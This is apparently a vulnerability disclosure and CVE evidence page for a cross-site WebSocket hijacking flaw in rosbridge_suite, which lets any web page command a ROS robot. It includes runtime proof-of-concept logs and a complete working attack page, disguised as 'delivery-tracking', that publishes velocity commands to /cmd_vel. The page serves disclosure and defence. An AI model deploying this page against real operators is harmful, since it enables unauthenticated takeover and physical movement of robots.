# rosbridge_suite — cross-origin WebSocket hijack, unauthenticated drive-by robot control (CAN-2026-2045486)

**MITRE CAN:** CAN-2026-2045486
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

RobotWebTools rosbridge_suite exposes a WebSocket bridge (default port 9090) whose check_origin() returns True unconditionally on all code branches, and the bridge ships with no authentication by default. Any web page visited by an operator on the robot's network can therefore open a cross-origin WebSocket to rosbridge and drive the robot: publish topics (e.g. /cmd_vel velocity commands), call services, and read every topic.

Verified at runtime in a ROS2 Humble container: an attack page served from a different origin connected to ws://localhost:9090, a /cmd_vel Publisher was created, and an echo subscriber captured Twist x=0.5 / z=0.5 (drive-by takeover, no credentials). Dedup: NVD zero results; repository GHSA only covers params_glob (unrelated); zero prior issues. CVSS 3.1: 8.0 (AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:H). Vendors notified 2026-11-25 (Fictionlab maintainers + security@openrobotics.org).

---

## Runtime PoC evidence

```
CVE 候选（未分配）— rosbridge_server Cross-Site WebSocket Hijacking（drive-by 机器人控制）
日期: 2026-11-25
受影响: RobotWebTools/rosbridge_suite 所有分支（ros2/master/humble/iron/jazzy/kilted/ros1）
  - websocket_handler.py L247-248: check_origin() 无条件 return True
  - 默认无鉴权（rosauth 可选且默认关闭）
版本实测: ros2 分支 clone @ 2026-11-25；运行环境 docker ros:humble-ros-base + ros-humble-rosbridge-server

=== 复现三步 ===
1) 受害机: rosbridge_websocket_launch.xml 启动，监听 :9090（默认）
2) 攻击页: http://127.0.0.1:8088/evil.html（攻击者源），页面 JS 连 ws://localhost:9090
3) 浏览器（受害者）打开攻击页后:

攻击页日志（origin=http://127.0.0.1:8088）:
  [+] connected to ws://localhost:9090 (cross-origin accepted)
  [+] published Twist to /cmd_vel #1..#5

rosbridge 日志:
  Rosbridge WebSocket server started on port 9090
  Client connected. 1 clients total.

ROS 图（容器内）:
  $ ros2 topic info /cmd_vel
  Type: geometry_msgs/msg/Twist
  Publisher count: 1          <- 发布者=攻击页面

  $ ros2 topic echo /cmd_vel --once
  linear:  x: 0.5  y: 0.0  z: 0.0
  angular: x: 0.0  y: 0.0  z: 0.5   <- 攻击页写入的速度指令被 ROS 图捕获

=== 影响 ===
- 运营者/工程师用浏览器任意网页即可 drive-by 完全控制 rosbridge:
  发布任意 topic（含 /cmd_vel 物理运动指令）、调用服务、读取全部话题数据
- 即使 rosbridge 只绑定 localhost 或机器人处于隔离网络，访问恶意网页即中招（通过受害者浏览器）
- check_origin 无条件 True 且无任何配置项可限制 origin（launcher 与 handler 均无 origin 配置）

=== 查重 ===
- NVD keywordSearch=rosbridge -> 0 条
- 仓库 GHSA 仅 GHSA-gw49-rmg5-6f5f（params_glob fail-open，2026-08-13，与 origin 无关）
- 仓库 issues 搜索 check_origin/origin/hijacking/csrf -> 0 条
```

## Attack page (evil.html)

```html
<!doctype html><html><body><h1>delivery-tracking</h1><div id=log></div>
<script>
const ws = new WebSocket("ws://localhost:9090");
const log = (m) => { document.getElementById("log").innerHTML += m + "<br>"; };
ws.onopen = () => {
  log("[+] connected to ws://localhost:9090 (cross-origin accepted)");
  ws.send(JSON.stringify({op:"advertise", topic:"/cmd_vel", type:"geometry_msgs/Twist"}));
  let n = 0;
  const t = setInterval(() => {
    ws.send(JSON.stringify({op:"publish", topic:"/cmd_vel",
      msg:{linear:{x:0.5,y:0.0,z:0.0}, angular:{x:0.0,y:0.0,z:0.5}}, seq:n++}));
    log("[+] published Twist to /cmd_vel #" + n);
  }, 1000);
  ws.onclose = () => clearInterval(t);
};
ws.onerror = () => log("[-] error");
</script></body></html>
```
